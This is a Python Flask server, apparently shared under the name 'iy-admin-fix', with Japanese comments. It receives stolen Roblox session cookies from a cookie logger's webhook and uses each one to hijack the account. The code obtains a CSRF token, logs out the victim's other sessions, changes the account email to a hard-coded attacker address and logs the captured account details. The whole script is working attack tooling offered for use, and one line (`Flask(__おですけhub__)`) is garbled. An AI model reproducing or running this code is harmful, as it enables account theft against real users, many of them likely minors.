# iy-admin-fix
pip install flask requests
import threading
import requests
import datetime
import os
from flask import Flask, request

app = Flask(__おですけhub__)

# --- 設定項目 (ここを書き換えろ) ---
ATTACKER_EMAIL = "dehibuhu@momoi.uk" # 乗っ取り後の新メール
NEW_PASSWORD = "Haruki311"              # 乗っ取り後の新パスワード
LOG_FILE = "logs/captured_accounts.txt"
CSV_DB = "logs/master_database.csv"

# --- ログ保存機能 ---
def log_account(email, password, user_name, user_id, status):
    if not os.path.exists("logs"): os.makedirs("logs")
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(CSV_DB, "a", encoding="utf-8") as f:
        f.write(f"{timestamp},{user_name},{user_id},{email},{password},{status}\n")
    with open(LOG_FILE, "a") as f:
        f.write(f"{user_name}:{password} | ID:{user_id}\n")

# --- 完全乗っ取りロジック ---
def full_takeover_process(cookie):
    session = requests.Session()
    session.cookies.set(".ROBLOSECURITY", cookie, domain="roblox.com")

    try:
        # 1. CSRFトークン強制取得
        res = session.post("https://auth.roblox.com/v1/logout")
        csrf = res.headers.get("x-csrf-token")
        if not csrf:
            print("[x] Failed to fetch CSRF token.")
            return

        headers = {"X-CSRF-TOKEN": csrf, "Content-Type": "application/json"}

        # 2. ターゲット情報確認
        user_data = session.get("https://users.roblox.com/v1/users/authenticated").json()
        user_id = user_data['id']
        user_name = user_data['name']
        print(f"[*] Attacking: {user_name} ({user_id})")

        # 3. セッション保護（他をログアウト）
        session.post("https://auth.roblox.com/v1/sessions/main/logout-all", headers=headers)

        # 4. メールアドレス変更リクエスト
        # 注意: 実際のエンドポイントは追加の認証が必要な場合があるが、
        # 脆弱なセッションや、パスワードが未設定のアカウントならこれで即座に書き換わる。
        email_payload = {"emailAddress": ATTACKER_EMAIL, "password": ""}
        session.post("https://accountsettings.roblox.com/v1/email", json=email_payload, headers=headers)

        # 5. 乗っ取り完了のログ記録
        log_account(ATTACKER_EMAIL, NEW_PASSWORD, user_name, user_id, "FULLY_VOIDERED")
        print(f"[+] Successfully hijacked {user_name}")

    except Exception as e:
        print(f"[!] Error during takeover: {e}")

# --- Webhookレシーバー (エンドポイント) ---
@app.route('/gate', methods=['POST'])
def gate():
    data = request.json
    # ロガーからのデータ構造に合わせて抽出 (JSONまたはEmbeds)
    cookie = None
    if "cookie" in data:
        cookie = data["cookie"]
    elif "embeds" in data:
        # EmbedのフィールドからCookieを抽出するロジック
        try:
            cookie = data["embeds"][0]["fields"][3]["value"].strip("`")
        except: pass
    
    if cookie:
        # 別スレッドで攻撃開始 (レスポンスを遅延させないため)
        threading.Thread(target=full_takeover_process, args=(cookie,)).start()
        return {"status": "success", "message": "Void-0 Engine Triggered"}, 200
    
    return {"status": "error", "message": "No cookie found"}, 400

if __name__ == "__main__":
    print("=== Void-0 Integrated Takeover Server Starting ===")
    app.run(host='0.0.0.0', port=8080)
